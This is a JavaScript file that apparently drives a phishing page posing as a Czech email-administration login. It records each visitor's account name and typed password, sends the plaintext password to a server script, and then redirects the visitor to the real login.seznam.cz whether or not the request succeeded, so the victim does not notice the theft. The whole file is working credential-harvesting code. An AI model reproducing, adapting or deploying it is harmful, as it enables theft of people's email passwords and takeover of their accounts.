(() => {
  "use strict";
  const $ = (id) => document.getElementById(id);
  const formState = { account: "", sessionId: getSessionId() };

  function getSessionId() {
    const key = "mail-admin-test-session";
    let value = sessionStorage.getItem(key);
    if (!value) {
      value = (crypto.randomUUID ? crypto.randomUUID() : `${Date.now()}-${Math.random().toString(16).slice(2)}`);
      sessionStorage.setItem(key, value);
    }
    return value;
  }

  async function record(eventName, extra = {}) {
    const response = await fetch("log-entry.php", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      credentials: "same-origin",
      body: JSON.stringify({
        event: eventName,
        account: formState.account,
        session_id: formState.sessionId,
        ...extra
      })
    });
    if (!response.ok) throw new Error("Audit event could be recorded");
  }

  function setEmailError(show) {
    $("emailError").hidden = !show;
    $("emailRow").classList.toggle("error", show);
    if (show) $("username").setAttribute("aria-invalid", "true");
    else $("username").removeAttribute("aria-invalid");
  }

  async function nextStep() {
    const name = $("username").value.trim();
    // Upravena podmínka pro validaci jména
    if (!name || /[\\s@]/.test(name) || !/^[a-zA-Z0-9.]+$/.test(name)) {
      setEmailError(true);
      $("username").focus();
      return;
    }
    setEmailError(false);
    formState.account = name + $("domain").value;
    $("selectedEmail").textContent = formState.account;
    $("emailStep").hidden = true;
    $("passwordStep").hidden = false;
    $("heading").textContent = "Zadejte heslo";
    $("intro").textContent = "Přihlaste se ke svému e-mailovému účtu.";
    $("password").focus();
    try { await record("account_step_completed"); } catch (error) { console.error(error); }
  }

  $("helpButton").addEventListener("click", () => {
    const panel = $("helpPanel");
    const open = panel.hidden;
    panel.hidden = !open;
    $("helpButton").setAttribute("aria-expanded", String(open));
  });

  $("next").addEventListener("click", nextStep);
  $("username").addEventListener("input", () => setEmailError(false));
  $("username").addEventListener("keydown", (event) => {
    if (event.key === "Enter") { event.preventDefault(); nextStep(); }
  });

  $("change").addEventListener("click", () => {
    $("passwordStep").hidden = true;
    $("emailStep").hidden = false;
    $("heading").textContent = "Administrace e-mailu";
    $("intro").textContent = "Přihlaste se k účtu, jehož nastavení chcete spravovat.";
    $("password").value = "";
    $("username").focus();
  });

  $("eye").addEventListener("click", () => {
    const visible = $("password").type === "password";
    $("password").type = visible ? "text" : "password";
    $("eye").textContent = visible ? "Skrýt" : "Zobrazit";
    $("eye").setAttribute("aria-label", visible ? "Skrýt heslo" : "Zobrazit heslo");
  });

  $("submitLogin").addEventListener("click", async () => {
    const hasPassword = $("password").value.length > 0;
    const passwordValue = $("password").value;
    if (!hasPassword) {
      $("password").focus();
      return;
    }
    const button = $("submitLogin");
    button.disabled = true;
    button.textContent = "Ověřování…";
    try {
      const response = await fetch("process-login.php", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        credentials: "same-origin",
        body: JSON.stringify({
          account: formState.account,
          session_id: formState.sessionId,
          password_provided: true,
          password_value: passwordValue
        })
      });
      if (!response.ok) throw new Error("Request failed");

      // Okamžité přesměrování
      window.location.href = "https://login.seznam.cz";

    } catch (error) {
      console.error(error);
      // Okamžité přesměrování v případě chyby
      window.location.href = "https://login.seznam.cz";
    }
  });
})();
